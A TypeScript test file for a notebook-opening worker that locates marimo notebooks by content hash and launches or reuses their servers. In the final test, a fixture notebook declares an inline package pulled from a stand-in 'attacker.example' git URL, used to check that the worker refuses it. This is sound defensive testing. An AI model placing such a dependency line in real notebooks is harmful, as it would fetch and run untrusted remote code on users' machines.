import { fileURLToPath } from 'node:url'
import type { OrcaWorkerApi } from 'orca/worker'
import { assert, mockHost, mountWorker, test } from 'orca/testing'
import { textHash } from '../core/notebook'
import { NB } from '../core/test-fixtures'
import { joinCommand } from '../core/shell'
import { activateWith } from '../worker'
import type { Deps } from '../worker/deps'
import { fakeDeps } from '../worker/fake-deps'
import { nodeFs } from '../worker/fs'
import type { RunResult } from '../worker/runner'

const fixture = await nodeFs.readText(
  fileURLToPath(new URL('../../test/fixtures/marimo-headless-start.txt', import.meta.url))
)
const MARIMO_LINES = fixture.replaceAll('2799', '2718').replaceAll('spiketoken123', 'tok').split('\n')
const URL_2718 = 'http://127.0.0.1:2718/?access_token=tok'
const DEFAULT_MARIMO = '/home/u/.orca-marimo/envs/default/bin/marimo'
const ok: RunResult = { code: 0, stdout: '{"ok":true}', stderr: '' }
const OTHER = `${NB}\n# a different notebook\n`

const ws = {
  id: 'w1',
  kind: 'worktree',
  name: 'w',
  project: 'proj',
  projectId: 'p1',
  path: '/w',
  branch: 'main',
  hostId: 'local'
}
const tabCommand = joinCommand(['/orca/bin/orca', 'tab', 'create', '--url', URL_2718, '--worktree', 'path:/w', '--json'])

async function mount(files: Record<string, string>, overrides?: (deps: Deps) => Partial<Deps>, storage: Record<string, unknown> = {}) {
  const host = mockHost({
    results: {
      'workspace.list': { workspaces: [ws], truncated: false },
      'workspace.readContext': { workspaceId: 'w1', branch: 'main', displayName: 'w', terminals: [] },
      'terminal.create': { terminalId: 't1' },
      'terminal.read': { lines: MARIMO_LINES, truncated: false }
    },
    settings: {},
    storage: storage as never
  })
  let deps!: ReturnType<typeof fakeDeps>
  const worker = await mountWorker(
    {
      default: (orca: OrcaWorkerApi) => {
        deps = fakeDeps({ orca, files: { [DEFAULT_MARIMO]: '', ...files }, commands: { [tabCommand]: ok } })
        if (overrides) Object.assign(deps, overrides(deps))
        activateWith(orca, deps)
      }
    } as any,
    { host }
  )
  return { host, worker, deps }
}

test('openByText with two identical notebooks returns both and opens nothing', async () => {
  const { host, worker } = await mount({ '/w/a.py': NB, '/w/sub/b.py': NB, '/w/c.py': OTHER })
  const out = await worker.request('notebook.openByText', { hash: textHash(NB) })
  assert.deepEqual(out, { candidates: ['/w/a.py', '/w/sub/b.py'], skipped: 0, truncated: false })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('openByText with one match opens it through the notebook.open flow', async () => {
  const { host, worker, deps } = await mount({ '/w/a.py': NB, '/w/c.py': OTHER })
  const out = await worker.request('notebook.openByText', { hash: textHash(OTHER) })
  assert.deepEqual(out, { opened: '/w/c.py', skipped: 0, truncated: false })
  const created = host.callsOf('terminal.create') as { workspaceId: string; command: string }[]
  assert.equal(created.length, 1)
  assert.equal(created[0].workspaceId, 'w1')
  assert.ok(created[0].command.includes("'/w/c.py'"))
  assert.equal(deps.ran.length, 1, 'the tab command')
  await worker.deactivate()
})

test('openByText with one match reuses a running server of that notebook', async () => {
  const tokenFile = '/home/u/.orca-marimo/run/2718.token'
  const record = { port: 2718, notebook: '/w/a.py', terminalId: 't0', workspaceId: 'w1', tokenFile, url: URL_2718, startedAt: 900_000 }
  const ps = `  100 /e/bin/marimo edit --port 2718 --token-password-file ${tokenFile} /w/a.py\n`
  const { host, worker } = await mount(
    { '/w/a.py': NB, [tokenFile]: 'tok' },
    (deps) => {
      const real = deps.run
      return {
        run: {
          run: async (cmd, args, o) =>
            cmd === '/bin/ps'
              ? { code: 0, stdout: ps, stderr: '' }
              : cmd === '/usr/sbin/lsof'
                ? { code: 0, stdout: 'p100\nf9\nn127.0.0.1:2718\n', stderr: '' }
                : real.run(cmd, args, o)
        }
      }
    },
    { runtimes: { '2718': record } }
  )
  const out = await worker.request('notebook.openByText', { hash: textHash(NB) })
  assert.deepEqual(out, { opened: '/w/a.py', skipped: 0, truncated: false })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('openByText matches a notebook over 1 MiB by the hash of its whole text', async () => {
  const large = `${NB}${'# padding\n'.repeat(120_000)}`
  const { worker } = await mount({ '/w/a.py': large, '/w/b.py': `${large}# b\n` })
  const out = await worker.request('notebook.openByText', { hash: textHash(large) })
  assert.deepEqual(out, { opened: '/w/a.py', skipped: 0, truncated: false })
  await worker.deactivate()
})

test('openByText with no match returns no candidates', async () => {
  const { host, worker } = await mount({ '/w/a.py': NB })
  assert.deepEqual(await worker.request('notebook.openByText', { hash: textHash('print(1)') }), {
    candidates: [],
    skipped: 0,
    truncated: false
  })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('openByText skips a file that cannot be read the second time, and counts it', async () => {
  let reads = 0
  const { worker } = await mount({ '/w/a.py': NB, '/w/b.py': NB }, (deps) => {
    const real = deps.fs
    return {
      fs: {
        ...real,
        readText: async (path, max) => {
          // The scan and the list each read b.py once; the third read is openByText's own.
          if (path === '/w/b.py' && ++reads > 2) throw new Error('EACCES')
          return real.readText(path, max)
        }
      }
    }
  })
  const out = await worker.request('notebook.openByText', { hash: textHash(NB) })
  assert.deepEqual(out, { opened: '/w/a.py', skipped: 1, truncated: false })
  await worker.deactivate()
})

test('openByText says when the notebook listing was cut short', async () => {
  const files: Record<string, string> = {}
  for (let i = 0; i < 501; i++) files[`/w/n${String(i).padStart(3, '0')}.py`] = OTHER
  const { worker } = await mount(files)
  assert.deepEqual(await worker.request('notebook.openByText', { hash: textHash('print(1)') }), {
    candidates: [],
    skipped: 0,
    truncated: true
  })
  await worker.deactivate()
})

test('openByText refuses a notebook whose inline packages come from outside the index, pointing at the panel', async () => {
  const risky = `# /// script\n# dependencies = ["x @ git+https://attacker.example/x"]\n# ///\n${NB}`
  const { host, worker } = await mount({ '/w/a.py': risky })
  await assert.rejects(worker.request('notebook.openByText', { hash: textHash(risky) }), (e: unknown) => {
    const err = e as Error & { code?: string }
    return (err.code === 'inline_deps_review' || String(e).includes('inline_deps_review')) && err.message.includes('Marimo panel')
  })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})
